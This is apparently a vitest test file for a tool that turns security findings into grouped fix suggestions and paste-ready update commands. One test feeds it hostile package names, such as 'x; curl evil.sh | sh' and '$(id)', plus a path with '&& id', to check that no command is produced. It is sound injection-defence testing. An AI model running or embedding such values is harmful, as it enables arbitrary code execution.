import { describe, expect, it } from 'vitest';
import { type FixableIssue, groupFixes } from './fixes.js';

const asset = (id: number, name: string, type: FixableIssue['asset']['type'] = 'repository') => ({ id, name, type });
const issue = (o: Partial<FixableIssue> & Pick<FixableIssue, 'asset'>, ruleId = 'rule', details: Record<string, unknown> = {}): FixableIssue => ({
  key: 'single:x',
  projects: [],
  kind: 'code',
  severity: 'medium',
  title: 'A title',
  knownExploited: false,
  upgradeTo: null,
  findings: [{ ruleId, details }],
  ...o,
});
const dep = (a: FixableIssue['asset'], pkg: string, upgradeTo: string | null, ecosystem = 'npm', o: Partial<FixableIssue> = {}) =>
  issue({ asset: a, kind: 'dependency', key: `dependency:lock:${pkg}`, upgradeTo, ...o }, 'CVE-1', { package: pkg, ecosystem });

describe('groupFixes', () => {
  const old = (a: FixableIssue['asset'], pkg: string, from: string, to: string, type = 'npm', file = 'package-lock.json', o: Partial<FixableIssue> = {}) =>
    issue({ asset: a, kind: 'dependency', key: `dependency:${file}:${pkg}`, upgradeTo: to, file, ...o }, 'CVE-1', { package: pkg, ecosystem: type, installedVersion: from });

  it('makes one update of what a lockfile can fix within major versions, with the command for it', () => {
    const [a, b] = [asset(1, 'acme/a'), asset(2, 'acme/b')];
    const fixes = groupFixes([
      old(a, 'vite', '7.3.7', '7.3.8', 'npm', 'package-lock.json', { severity: 'critical', knownExploited: true }),
      old(a, 'nanoid', '3.3.12', '3.3.18'),
      old(a, 'qs', '6.15.2', '6.16.0', 'npm', 'infra/package-lock.json'),
      old(a, 'laravel/framework', 'v11.0.0', 'v11.4.0', 'composer', 'composer.lock'),
      old(b, 'nanoid', '3.3.12', '3.3.18'),
    ]);
    expect(fixes.map((f) => [f.title, f.assets[0].name, f.file, f.command])).toEqual([
      ['Update vite and nanoid', 'acme/a', 'package-lock.json', 'npm audit fix'],
      ['Update laravel/framework to v11.4.0', 'acme/a', 'composer.lock', 'composer update laravel/framework --with-all-dependencies'],
      ['Update nanoid to 3.3.18', 'acme/b', 'package-lock.json', 'npm audit fix'],
      ['Update qs to 6.16.0', 'acme/a', 'infra/package-lock.json', '(cd infra && npm audit fix)'],
    ]);
    expect(fixes[0]).toMatchObject({ severity: 'critical', knownExploited: true, issues: ['1:dependency:package-lock.json:vite', '1:dependency:package-lock.json:nanoid'] });
  });

  it('keeps a new major version apart, once for every repository that needs it', () => {
    const fixes = groupFixes([
      old(asset(1, 'a'), 'minimatch', '10.2.4', '11.0.8'),
      old(asset(2, 'b'), 'minimatch', '9.0.0', '11.0.8', 'pnpm'),
      old(asset(1, 'a'), 'esbuild', '0.24.0', '0.25.0'),
      old(asset(1, 'a'), 'minimatch', '1.0.0', '2.0.0', 'pip'),
      dep(asset(1, 'a'), 'ip', null),
    ]);
    expect(fixes.map((f) => f.title).sort()).toEqual([
      'Decide on ip: no fixed version yet',
      'Upgrade esbuild to 0.25.0 (new major version)',
      'Upgrade minimatch to 11.0.8 (new major version)',
      'Upgrade minimatch to 2.0.0 (new major version)',
    ]);
    expect(fixes.find((f) => f.title.includes('11.0.8'))!.assets).toHaveLength(2);
    expect(fixes.every((f) => f.command === null)).toBe(true);
  });

  it('gives no command to paste when a name from a lockfile could run something else', () => {
    const command = (pkg: string, file = 'pnpm-lock.yaml') => groupFixes([old(asset(1, 'a'), pkg, '1.0.0', '1.0.1', 'pnpm', file)])[0].command;
    expect(command('@scope/ok')).toBe('pnpm update --depth Infinity @scope/ok');
    for (const bad of ['x; curl evil.sh | sh', '$(id)', '--global', 'a\nb']) expect(command(bad)).toBeNull();
    expect(command('ok', 'a && id/pnpm-lock.yaml')).toBeNull();
  });

  it('turns every vulnerable package on servers into one update to install', () => {
    const web = asset(1, 'web-1', 'host');
    const fixes = groupFixes([
      dep(web, 'openssl', '3.0.2-1', 'ubuntu'),
      dep(web, 'perl', null, 'ubuntu'),
      dep(asset(2, 'web-2', 'host'), 'openssl', '3.0.2-1', 'ubuntu'),
      issue({ asset: web, kind: 'host', key: 'single:host:security-updates' }, 'host:security-updates'),
    ]);
    expect(fixes).toHaveLength(1);
    expect(fixes[0]).toMatchObject({ title: 'Install OS updates' });
    expect(fixes[0].assets).toHaveLength(2);
    expect(fixes[0].issues).toHaveLength(4);
  });

  it('says what to do in words that hold for every asset', () => {
    const host = (key: string, title: string) => issue({ asset: asset(1, 'web-1', 'host'), kind: 'host', key: `single:host:${key}`, title }, `host:${key.split(':')[0]}`);
    const site = (rule: string, title: string) => issue({ asset: asset(2, 'acme.com', 'domain'), kind: 'web', key: `single:${rule}`, title }, rule);
    const titles = groupFixes([
      host('ssh:root-password', 'Root can log in over SSH with a password'),
      host('ssh:passwords', 'SSH accepts passwords'),
      host('exposed:6379', 'Redis accepts connections from the network on port 6379'),
      site('headers.csp', 'No Content-Security-Policy header on acme.com'),
      site('jenkins.exposed', 'Jenkins login is publicly reachable on acme.com'),
      site('leak.stripe-key', 'Stripe secret key in JavaScript shipped to visitors'),
    ]).map((f) => f.title);
    expect(titles.sort()).toEqual([
      'Add a Content-Security-Policy header',
      'Close Redis to the network (port 6379)',
      'Jenkins login is publicly reachable',
      'Rotate the Stripe secret key exposed in your site’s JavaScript',
      'Turn off SSH password logins',
    ]);
  });

  it('puts exploited first, then severity, then what covers the most assets', () => {
    const major = (id: number, pkg: string, o: Partial<FixableIssue>) => old(asset(id, `r${id}`), pkg, '1.0.0', '2.0.0', 'npm', 'package-lock.json', o);
    const order = groupFixes([
      major(1, 'one', { severity: 'critical' }),
      major(1, 'two', { severity: 'critical' }),
      major(2, 'two', { severity: 'low' }),
      major(1, 'kev', { severity: 'medium', knownExploited: true }),
    ]).map((f) => f.title.split(' ')[1]);
    expect(order).toEqual(['kev', 'two', 'one']);
  });
});
